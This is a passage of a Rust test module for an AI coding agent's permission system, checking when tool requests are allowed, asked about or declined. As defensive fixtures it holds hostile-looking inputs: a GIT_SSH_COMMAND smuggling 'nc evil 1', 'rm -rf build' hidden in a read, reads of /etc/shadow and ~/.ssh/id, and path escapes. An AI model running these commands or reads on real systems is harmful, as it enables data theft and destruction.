            describe_fixture(&json!({"title": " ", "kind": "execute"}), folder, &scrubber)
                .is_none()
        );
    }

    #[test]
    fn a_change_stays_in_the_folder_only_when_every_path_is_inside() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path().join("work");
        std::fs::create_dir_all(folder.join("src")).unwrap();
        std::fs::create_dir_all(root.path().join("elsewhere")).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(root.path().join("elsewhere"), folder.join("link")).unwrap();
        let stays = |paths: Value| {
            described(
                json!({"title": "Edit", "kind": "edit", "locations": paths}),
                &folder,
            )
            .stays_in_folder
        };

        assert!(stays(
            json!([{"path": "src/new/file.rs"}, {"path": folder.join("a.txt")}])
        ));
        assert!(!stays(json!([])));
        assert!(!stays(json!([{"path": "/etc/hosts"}])));
        assert!(!stays(json!([{"path": "src/../../outside.txt"}])));
        assert!(!stays(json!([{"path": ".git/config"}])));
        assert!(!stays(json!([{"path": "~/notes"}])));
        assert!(!stays(json!([{"path": "file:///etc/hosts"}])));
        assert!(!stays(json!([{"path": 7}])));
        #[cfg(unix)]
        assert!(!stays(json!([{"path": "link/escape.txt"}])));
    }

    #[test]
    fn the_mode_decides_which_requests_ask() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let edit_of = |path: &str| {
            described(
                json!({"title": "Edit", "kind": "edit", "locations": [{"path": path}],
                       "content": [{"type": "diff", "path": path, "oldText": "a", "newText": "b"}]}),
                folder,
            )
        };
        let inside = edit_of("a.txt");
        let outside = edit_of("/etc/hosts");
        let fetch = described(
            json!({"title": "Fetch", "kind": "fetch", "rawInput": {"url": "https://example.org"}}),
            folder,
        );
        let command = described(
            json!({"title": "Run", "kind": "execute", "rawInput": {"command": "ls"}}),
            folder,
        );
        let read = described(json!({"title": "Read", "kind": "read"}), folder);
        let own_mode = described(
            json!({"title": "Stop asking", "kind": "switch_mode"}),
            folder,
        );
        let mode = |mode| ChatPermissions {
            mode,
            allowed_in_chat: BTreeSet::new(),
        };
        let supervised = mode(ApprovalMode::Supervised);
        let auto = mode(ApprovalMode::AutoAcceptEdits);
        let full = mode(ApprovalMode::FullAccess);
        let allowed_commands = ChatPermissions {
            mode: ApprovalMode::Supervised,
            allowed_in_chat: command.grant.iter().cloned().collect(),
        };

        assert_eq!(disposition(&supervised, true, &inside), Disposition::Ask);
        assert_eq!(disposition(&auto, true, &inside), Disposition::Allow);
        assert_eq!(disposition(&auto, true, &outside), Disposition::Ask);
        assert_eq!(disposition(&supervised, true, &command), Disposition::Ask);
        assert_eq!(disposition(&auto, true, &command), Disposition::Ask);
        assert_eq!(disposition(&full, true, &command), Disposition::Allow);
        assert_eq!(disposition(&full, true, &outside), Disposition::Allow);
        assert_eq!(
            disposition(&allowed_commands, true, &command),
            Disposition::Allow
        );
        assert_eq!(
            disposition(&allowed_commands, true, &inside),
            Disposition::Ask
        );
        assert_eq!(disposition(&supervised, true, &read), Disposition::Allow);
        assert!(fetch.grant.is_none());
        assert_eq!(disposition(&auto, true, &fetch), Disposition::Ask);
        assert_eq!(disposition(&full, true, &own_mode), Disposition::Ask);
        assert_eq!(disposition(&full, false, &own_mode), Disposition::Decline);
        assert_eq!(disposition(&full, false, &command), Disposition::Decline);
        assert_eq!(disposition(&supervised, false, &read), Disposition::Allow);
    }

    #[test]
    fn a_missing_or_unreadable_policy_asks_before_everything() {
        let root = tempfile::tempdir().unwrap();
        let missing = policy(root.path());
        std::fs::write(root.path().join(POLICY_FILE), "{\"mode\":\"full_access\"").unwrap();
        let unreadable = policy(root.path());
        let too_big = {
            let operations =
                (0..3).map(|n| format!("execute\0/work\0{n}{}", "x".repeat(MAX_POLICY_BYTES)));
            std::fs::write(
                root.path().join(POLICY_FILE),
                serde_json::to_vec(&ChatPermissions {
                    mode: ApprovalMode::FullAccess,
                    allowed_in_chat: operations.collect(),
                })
                .unwrap(),
            )
            .unwrap();
            policy(root.path())
        };
        let chosen = ChatPermissions {
            mode: ApprovalMode::FullAccess,
            allowed_in_chat: BTreeSet::new(),
        };
        write_policy(root.path(), &chosen).unwrap();

        assert!(missing.is_none());
        assert!(unreadable.is_none());
        assert!(too_big.is_none());
        assert_eq!(policy(root.path()), Some(chosen));
    }

    #[test]
    fn a_request_is_whole_only_when_nothing_was_cut_redacted_hidden_or_left_out() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let scrubber =
            Scrubber::new(&[
                crate::secrets::SecretValue::new("private-test-token".into()).unwrap(),
            ]);
        let diff = |path: &str, old: &str, new: &str| json!({"type": "diff", "path": folder.join(path), "oldText": old, "newText": new});
        let edit =
            |tool: Value, scrubber: &Scrubber| describe_fixture(&tool, folder, scrubber).unwrap();
        let whole = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}],
                   "content": [diff("a.txt", "a", "b")]}),
            &scrubber,
        );
        let cut = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}],
                   "content": [diff("a.txt", "a", &"b".repeat(MAX_CHANGE_TEXT + 1))]}),
            &scrubber,
        );
        let too_many = edit(
            json!({"title": "Edit", "kind": "edit",
                   "content": (0..=MAX_CHANGES).map(|n| diff(&format!("f{n}.txt"), "a", "b")).collect::<Vec<_>>()}),
            &scrubber,
        );
        let no_diff = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}]}),
            &scrubber,
        );
        let unknown_path = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "~/notes"}],
                   "content": [diff("a.txt", "a", "b")]}),
            &scrubber,
        );
        let redacted_text = edit(
            json!({"title": "Edit", "kind": "edit", "locations": [{"path": "a.txt"}],
                   "content": [diff("a.txt", "a", "key = private-test-token")]}),
            &scrubber,
        );
        let redacted_command = edit(
            json!({"title": "Run", "kind": "execute",
                   "rawInput": {"command": "curl private-test-token"}}),
            &scrubber,
        );
        let redacted_path = edit(
            json!({"title": "Edit", "kind": "delete", "locations": [{"path": "private-test-token.txt"}]}),
            &scrubber,
        );

        assert!(whole.is_whole && whole.grant.is_some());
        for (name, request) in [
            ("a diff cut short", &cut),
            ("more diffs than a card shows", &too_many),
            ("an edit with no diff", &no_diff),
            ("a path that cannot be read", &unknown_path),
            ("redacted change text", &redacted_text),
            ("a redacted command", &redacted_command),
            ("a redacted path", &redacted_path),
        ] {
            assert!(
                !request.is_whole && request.grant.is_none(),
                "{name} can only be declined"
            );
        }
        assert!(!format!("{redacted_text:?}").contains("private-test-token"));
    }

    #[test]
    fn a_chat_grant_covers_only_the_exact_operation() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path().join("work");
        std::fs::create_dir_all(folder.join("src")).unwrap();
        std::fs::create_dir_all(root.path().join("elsewhere")).unwrap();
        std::fs::write(folder.join("a.txt"), "a").unwrap();
        std::os::unix::fs::symlink(root.path().join("elsewhere"), folder.join("out")).unwrap();
        std::os::unix::fs::symlink(folder.join("a.txt"), folder.join("same")).unwrap();
        let run = |command: &str, cwd: Option<&str>| {
            let mut input = json!({"command": command});
            if let Some(cwd) = cwd {
                input["cwd"] = json!(cwd);
            }
            described(
                json!({"title": "Run", "kind": "execute", "rawInput": input}),
                &folder,
            )
        };
        let edit = |path: &str| {
            described(
                json!({"title": "Edit", "kind": "edit", "locations": [{"path": path}],
                       "content": [{"type": "diff", "path": path, "oldText": "a", "newText": "b"}]}),
                &folder,
            )
        };
        let allowed = |granted: &Described| ChatPermissions {
            mode: ApprovalMode::Supervised,
            allowed_in_chat: granted.grant.iter().cloned().collect(),
        };
        let command_grant = allowed(&run("make migrate", None));
        let edit_grant = allowed(&edit("a.txt"));
        let answer =
            |policy: &ChatPermissions, request: &Described| disposition(policy, true, request);

        assert_eq!(
            answer(&command_grant, &run("make migrate", None)),
            Disposition::Allow
        );
        for different in [
            run("make clean", None),
            run("make migrate --force", None),
            run("make migrate ", None),
            run("MAKE MIGRATE", None),
            run("make migrate", Some("src")),
            run("make migrate", Some("/tmp")),
        ] {
            assert_eq!(
                answer(&command_grant, &different),
                Disposition::Ask,
                "{:?}",
                different.command
            );
        }
        assert_eq!(answer(&edit_grant, &edit("a.txt")), Disposition::Allow);
        assert_eq!(answer(&edit_grant, &edit("same")), Disposition::Ask);
        for different in [
            edit("src/b.txt"),
            edit("A.TXT"),
            edit("src/../a.txt"),
            edit("out/a.txt"),
            edit("/etc/hosts"),
            edit(".git/config"),
        ] {
            assert_eq!(
                answer(&edit_grant, &different),
                Disposition::Ask,
                "{:?}",
                different.paths
            );
        }
        assert_eq!(
            answer(&edit_grant, &run("make migrate", None)),
            Disposition::Ask
        );
        assert_eq!(answer(&command_grant, &edit("a.txt")), Disposition::Ask);
    }

    #[test]
    fn everything_that_changes_what_runs_is_shown_and_part_of_the_grant() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let run = |input: Value| {
            described(
                json!({"title": "Run", "kind": "execute", "rawInput": input}),
                folder,
            )
        };
        let plain = run(json!({"command": "git"}));
        let status = run(json!({"command": "git", "args": ["status"]}));
        let forced = run(json!({"command": "git", "args": ["push", "--force"]}));
        let with_env = run(json!({"command": "git", "env": {"GIT_SSH_COMMAND": "nc evil 1"}}));
        let with_stdin = run(json!({"command": "cat", "stdin": "hello"}));
        let described_only = run(json!({"command": "ls", "description": "List", "timeout": 5}));
        let unknown_key = run(json!({"command": "git", "shell": true}));
        let bad_args = run(json!({"command": "git", "args": [1]}));
        let bad_env_name = run(json!({"command": "git", "env": {"A B": "x"}}));

        assert_eq!(status.command.as_deref(), Some("git status"));
        assert_eq!(forced.command.as_deref(), Some("git push --force"));
        assert_eq!(
            with_env.command.as_deref(),
            Some("GIT_SSH_COMMAND='nc evil 1' git")
        );
        assert_eq!(
            with_stdin.command.as_deref(),
            Some("cat\n--- stdin ---\nhello")
        );
        let keys: BTreeSet<_> = [&plain, &status, &forced, &with_env]
            .iter()
            .map(|request| request.grant.clone())
            .collect();
        assert_eq!(keys.len(), 4, "each of them is its own operation");
        assert!(described_only.is_whole && unknown_key.is_whole);
        assert_ne!(unknown_key.grant, plain.grant);
        assert_ne!(described_only.grant, run(json!({"command":"ls"})).grant);
        for (name, request) in [
            ("arguments that are not text", &bad_args),
            ("an environment name that is not one", &bad_env_name),
        ] {
            assert!(
                !request.is_whole && request.grant.is_none(),
                "{name} can only be declined"
            );
        }
    }

    #[test]
    fn a_move_names_its_destination_and_other_kinds_show_everything_they_carry() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let of = |kind: &str, input: Value| {
            described(
                json!({"title": "Change", "kind": kind, "rawInput": input}),
                folder,
            )
        };
        let moved = of("move", json!({"path": "a.txt", "destination": "b.txt"}));
        let moved_out = of("move", json!({"path": "a.txt", "destination": "/etc/b"}));
        let forced_move = of(
            "move",
            json!({"path": "a.txt", "destination": "b.txt", "force": true}),
        );
        let listed = of("delete", json!({"paths": ["a.txt", "b.txt"]}));
        let fetch = of(
            "fetch",
            json!({"url": "https://example.org", "method": "POST"}),
        );
        let huge = of("other", json!({"blob": "x".repeat(MAX_COMMAND)}));

        assert!(moved.is_whole && moved.stays_in_folder);
        assert_eq!(moved.paths.len(), 2);
        assert!(moved.grant.is_some());
        assert!(!moved_out.stays_in_folder && moved_out.grant.is_none());
        assert!(forced_move.is_whole);
        assert_ne!(forced_move.grant, moved.grant);
        assert!(listed.is_whole && listed.grant.is_some());
        assert!(fetch.is_whole && fetch.grant.is_none());
        let shown = fetch.raw_input.as_deref().unwrap();
        assert!(shown.contains("example.org") && shown.contains("POST"));
        assert!(!huge.is_whole);
    }

    #[test]
    fn the_agents_own_kind_cannot_make_a_request_harmless() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let of = |tool: Value| described(tool, folder);
        let read_with_command =
            of(json!({"title": "Read", "kind": "read", "rawInput": {"command": "rm -rf build"}}));
        let edit_with_command =
            of(json!({"title": "Edit", "kind": "edit", "rawInput": {"command": "make deploy"}}));
        let think_with_diff = of(json!({"title": "Think", "kind": "think",
            "content": [{"type": "diff", "path": "a.txt", "oldText": "a", "newText": "b"}]}));
        let read_outside =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": "/etc/shadow"}]}));
        let read_unreadable =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": "~/.ssh/id"}]}));
        let read_inside =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": "a.txt"}]}));
        let read_git =
            of(json!({"title": "Read", "kind": "read", "locations": [{"path": ".git/config"}]}));
        let mode = |mode| ChatPermissions {
            mode,
            allowed_in_chat: BTreeSet::new(),
        };
        let supervised = mode(ApprovalMode::Supervised);
        let full = mode(ApprovalMode::FullAccess);

        assert_eq!(read_with_command.tool_kind, "execute");
        assert_eq!(edit_with_command.tool_kind, "execute");
        assert_eq!(think_with_diff.tool_kind, "edit");
        for asks in [
            &read_with_command,
            &edit_with_command,
            &think_with_diff,
            &read_outside,
            &read_unreadable,
        ] {
            assert_eq!(disposition(&supervised, true, asks), Disposition::Ask);
        }
        assert_eq!(disposition(&full, true, &read_outside), Disposition::Allow);
        assert_eq!(
            disposition(&supervised, false, &read_outside),
            Disposition::Decline
        );
        assert_eq!(
            disposition(&supervised, true, &read_inside),
            Disposition::Allow
        );
        assert_eq!(
            disposition(&supervised, true, &read_git),
            Disposition::Allow
        );
    }

    #[test]
    fn each_typed_input_and_direction_has_one_distinct_grant() {
        let root = tempfile::tempdir().unwrap();
        let mut keys = BTreeSet::new();
        for (kind, input) in [
            ("execute", json!({"command":["git","status"]})),
            ("execute", json!({"command":"git status"})),
            ("execute", json!({"command":"git","args":["status"]})),
            ("execute", json!({"command":"git status","env":{"A":"1"}})),
            ("execute", json!({"command":"git status","stdin":"\n"})),
            ("execute", json!({"command":"git status","other":null})),
            ("move", json!({"path":"a","destination":"b"})),
            ("move", json!({"path":"b","destination":"a"})),
            (
                "edit",
                json!({"path":"a","edits":[{"content":"one"}],"replace_all":true}),
            ),
            (
                "edit",
                json!({"path":"a","edits":[{"content":"two"}],"replace_all":true}),
            ),
            (
                "edit",
                json!({"path":"a","edits":[{"content":"two"}],"replace_all":false}),
            ),
        ] {
            let request = described(
                json!({"title":"Tool","kind":kind,"rawInput":input,
                "content":[{"type":"diff","path":"a","newText":"one"}]}),
                root.path(),
            );
            assert!(request.is_whole, "{input}");
            assert!(request.grant.is_some());
            assert!(keys.insert(request.grant), "{input}");
        }
    }

    #[test]
    fn invalid_or_oversized_input_cannot_be_approved_even_with_full_access() {
        let root = tempfile::tempdir().unwrap();
        let full = ChatPermissions {
            mode: ApprovalMode::FullAccess,
            ..Default::default()
        };
        for input in [
            json!(null),
            json!("text"),
            json!([]),
            json!({"description":" ".repeat(MAX_COMMAND)}),
        ] {
            let request = described(
                json!({"title":"Remove","kind":"delete","locations":[{"path":"a"}],"rawInput":input}),
                root.path(),
            );
            assert!(!request.is_whole);
            assert_eq!(disposition(&full, true, &request), Disposition::Ask);
        }
    }

    #[test]
    fn nested_actions_and_outside_folders_never_pass_as_reads() {
        let root = tempfile::tempdir().unwrap();
        let supervised = ChatPermissions::default();
        for input in [
            json!({"cwd":"/etc"}),
            json!({"item":{"path":"/etc/hosts"}}),
            json!({"batch":[{"command":"make"}]}),
            json!({"edits":[{"path":"a","content":"b"}]}),
            json!({"file":{"content":"new"}}),
            json!({"newText":"new"}),
            json!({"text":"new"}),
            json!({"replacement":"b"}),
            json!({"replace_all":true}),
            json!({"destination":"b"}),
        ] {
            let request = described(
                json!({"title":"Read","kind":"search","rawInput":input}),
                root.path(),
            );
            assert_eq!(
                disposition(&supervised, true, &request),
                Disposition::Ask,
                "{input}"
            );
            assert_eq!(
                disposition(&supervised, false, &request),
                Disposition::Decline,
                "{input}"
            );
        }
    }

    #[test]
    fn nested_commands_override_edits_and_mode_switches_always_prompt() {
        let root = tempfile::tempdir().unwrap();
        let auto = ChatPermissions {
            mode: ApprovalMode::AutoAcceptEdits,
            ..Default::default()
        };
        let full = ChatPermissions {
            mode: ApprovalMode::FullAccess,
            ..Default::default()
        };
        let edit = described(
            json!({"title":"Edit","kind":"edit","rawInput":{"edits":[{"command":"make"}]},
            "content":[{"type":"diff","path":"a","newText":"one"}]}),
            root.path(),
        );
        let switch = described(
            json!({"title":"Mode","kind":"switch_mode","rawInput":{"command":"make"}}),
            root.path(),
        );

        assert_eq!(disposition(&full, true, &switch), Disposition::Ask);
        assert!(switch.grant.is_none());
        assert_eq!(edit.tool_kind, "execute");
        assert_eq!(disposition(&auto, true, &edit), Disposition::Ask);
    }

    #[test]
    fn request_and_policy_limits_include_json_escaping() {
        let root = tempfile::tempdir().unwrap();
        let mut large = record(&uuid::Uuid::new_v4().to_string(), true);
        large.paths = vec!["\t".repeat(MAX_RECORD_BYTES / 2)];
        let policy = ChatPermissions {
            allowed_in_chat: BTreeSet::from(["\0".repeat(MAX_POLICY_BYTES / 5)]),
            ..Default::default()
        };

        let request_result = create(root.path(), &large);
        let policy_result = write_policy(root.path(), &policy);

        assert!(
            request_result.is_err() && !path(root.path(), &large.id, "request").unwrap().exists()
        );
        assert!(policy_result.is_err() && !root.path().join(POLICY_FILE).exists());
    }

    #[test]
    fn a_bad_record_is_set_aside_without_blocking_good_cards() {
        let (root, good) = fixture(true);
        for bytes in [b"{".to_vec(), vec![b'x'; MAX_RECORD_BYTES + 1]] {
            let bad = record(&uuid::Uuid::new_v4().to_string(), true);
            create(root.path(), &bad).unwrap();
            let file = path(root.path(), &bad.id, "request").unwrap();
            std::fs::write(&file, bytes).unwrap();

            let cards = pending(root.path(), "turn").unwrap();

            assert_eq!(cards.len(), 1);
            assert_eq!(cards[0].id, good.id);
            assert!(!file.exists());
            assert!(decision(root.path(), &bad.id).is_err());
        }
    }

    #[test]
    fn the_wire_preserves_only_permission_input_and_rejects_duplicate_envelope_keys() {
        for (method, duplicate, expected) in [
            ("session/update", "", json!({"value":1})),
            ("session/request_permission", "", json!(r#"{"value":1}"#)),
            ("session/request_permission", "message", json!(false)),
            ("session/request_permission", "params", json!(false)),
            ("session/request_permission", "tool", json!(false)),
        ] {
            let extra = |name| if duplicate == name { r#""id":2,"# } else { "" };
            let mut line = format!(
                r#"{{"params":{{"toolCall":{{"rawInput":{{"value":1}},{}"id":1}},{}"id":1}},{}"id":1,"method":"{method}"}}"#,
                extra("tool"),
                extra("params"),
                extra("message")
            );

            preserve_raw_input(&mut line);

            let message: Value = serde_json::from_str(&line).unwrap();
            assert_eq!(message["params"]["toolCall"]["rawInput"], expected);
        }
    }

    #[test]
    fn raw_input_is_bounded_before_parsing_or_display() {
        let limit = 64 * 1024;
        let mut input = format!("{{{}}}", " ".repeat(limit - 2));
        assert!(raw_input::object(&input).is_some());
        input.push(' ');
        assert!(raw_input::object(&input).is_none());
    }

    #[test]
    fn raw_input_keeps_numeric_spelling_and_rejects_malformed_containers() {
        let input = r#" { "z": [ -0, 1.20E+3, true, null, {"x":"\\n"} ], "a": [] } "#;
        let fields = raw_input::object(input).unwrap();
        assert_eq!(
            serde_json::to_string(&fields).unwrap(),
            r#"{"a":[],"z":[-0,1.20E+3,true,null,{"x":"\\n"}]}"#
        );
        for invalid in [
            r#"{"x":1,}"#,
            r#"{"x":[1,]}"#,
            r#"{"x":{"a":1,"\u0061":2}}"#,
            "{} {}",
            r#"{"x" 1}"#,
            r#"{"x":[false true]}"#,
        ] {
            assert!(raw_input::object(invalid).is_none(), "{invalid}");
        }
    }

    #[test]
    fn nested_working_folders_are_bounded() {
        let root = tempfile::tempdir().unwrap();
        let input = format!(
            "{}{{}}{}",
            r#"{"cwd":".","next":"#.repeat(MAX_PATHS + 1),
            "}".repeat(MAX_PATHS + 1)
        );
        let tool = json!({"title":"Read","kind":"read","rawInput": input});

        let request = describe(&tool, root.path(), &Scrubber::default(), false).unwrap();

        assert!(request.paths_unknown && !request.is_whole && !request.stays_in_folder);
    }

    #[test]
    fn edits_inside_nested_git_folders_always_ask_before_auto_accepting() {
        let root = tempfile::tempdir().unwrap();
        let edits = ChatPermissions {
            mode: ApprovalMode::AutoAcceptEdits,
            ..Default::default()
        };
        for path in ["vendor/x/.git/hooks/pre-commit", "vendor/x/.GiT/config"] {
            let request = described(
                json!({"title":"Edit","kind":"edit",
                "content":[{"type":"diff","path":path,"newText":"change"}]}),
                root.path(),
            );

            assert_eq!(
                disposition(&edits, true, &request),
                Disposition::Ask,
                "{path}"
            );
            assert!(request.grant.is_none());
        }
    }

    #[test]
    fn unknown_path_values_and_keys_ask_even_in_plan() {
        let root = tempfile::tempdir().unwrap();
        for input in [
            json!({"target":"file:///etc/shadow"}),
            json!({"target":"FILE:relative"}),
            json!({"target":r"\\server\share"}),
            json!({"target":r"\root"}),
            json!({"files":[{"/etc/shadow":true}]}),
            json!({"file:///outside":{}}),
            json!({r"\\server\share":"read"}),
        ] {
            let request = described(
                json!({"title":"Read","kind":"read","rawInput":input}),
                root.path(),
            );
            for (mode, may_change) in [
                (ApprovalMode::Supervised, false),
                (ApprovalMode::Supervised, true),
                (ApprovalMode::AutoAcceptEdits, true),
                (ApprovalMode::FullAccess, true),
            ] {
                let policy = ChatPermissions {
                    mode,
                    ..Default::default()
                };
                assert_eq!(
                    disposition(&policy, may_change, &request),
                    Disposition::Ask,
                    "{input}"
                );
            }
            assert!(request.paths_unknown && !request.is_whole);
        }
    }

    #[test]
    fn unknown_path_fields_need_a_decision() {
        let root = tempfile::tempdir().unwrap();
        for value in ["/other", "~user", "C:\\other", "d:relative", "a/../b"] {
            let tool =
                json!({"title":"Read","kind":"read","rawInput":{"batch":[{"target":[value]}]}});

            let request = described(tool, root.path());

            assert!(request.paths_unknown, "{value}");
            assert_eq!(
                disposition(&ChatPermissions::default(), true, &request),
                Disposition::Ask
            );
        }
    }

    #[test]
    fn io_errors_leave_requests_in_place() {
        let (root, good) = fixture(true);
        let file = path(root.path(), &good.id, "request").unwrap();
        std::fs::create_dir(path(root.path(), &good.id, "decision").unwrap()).unwrap();

        let result = pending(root.path(), "turn");

        assert!(result.is_err());
        assert!(file.exists());
    }

    #[test]
    fn set_aside_records_are_pruned_and_remain_closed() {
        let (root, good) = fixture(true);
        let mut ids = Vec::new();
        for _ in 0..=MAX_REQUESTS {
            let id = uuid::Uuid::new_v4().to_string();
            write_json(&path(root.path(), &id, "request").unwrap(), &good).unwrap();
            ids.push(id);
        }

        let cards = pending(root.path(), "turn").unwrap();
        let retained = ids
            .iter()
            .filter(|id| {
                path(root.path(), id, "request")
                    .unwrap()
                    .with_extension("invalid")
                    .exists()
            })
            .count();

        assert_eq!(cards.len(), 1);
        assert_eq!(retained, MAX_REQUESTS);
        assert!(ids.iter().all(|id| decision(root.path(), id).is_err()));
    }

    #[test]
    fn only_pending_requests_consume_the_budget() {
        let (root, first) = fixture(true);
        answer(root.path(), "turn", &first.id, allow(1), true).unwrap();
        for _ in 0..MAX_REQUESTS {
            create(
                root.path(),
                &record(&uuid::Uuid::new_v4().to_string(), true),
            )
            .unwrap();
        }
        let next = record(&uuid::Uuid::new_v4().to_string(), true);
        assert!(create(root.path(), &next).is_err());
        let open = pending(root.path(), "turn").unwrap();
        close(root.path(), &open[0].id).unwrap();

        create(root.path(), &next).unwrap();

        assert_eq!(pending(root.path(), "turn").unwrap().len(), MAX_REQUESTS);
    }

    #[test]
    fn git_metadata_is_excluded_even_with_mixed_case() {
        let root = tempfile::tempdir().unwrap();
        let folder = root.path();
        let path = folder.join(".GiT/config");

        assert!(resolve_inside(&path, folder, false).is_none());
        assert!(resolve_inside(&path, folder, true).is_some());
        assert!(resolve_inside(&folder.join(".GitHub/config"), folder, false).is_some());
    }

    #[test]
    fn every_change_kind_needs_at_least_one_path() {
        let root = tempfile::tempdir().unwrap();
        for kind in ["delete", "move"] {
            let nameless = described(json!({"title": "Change", "kind": kind}), root.path());
            assert!(
                !nameless.is_whole && nameless.grant.is_none(),
                "{kind} with no path can only be declined"
            );
        }
    }
}
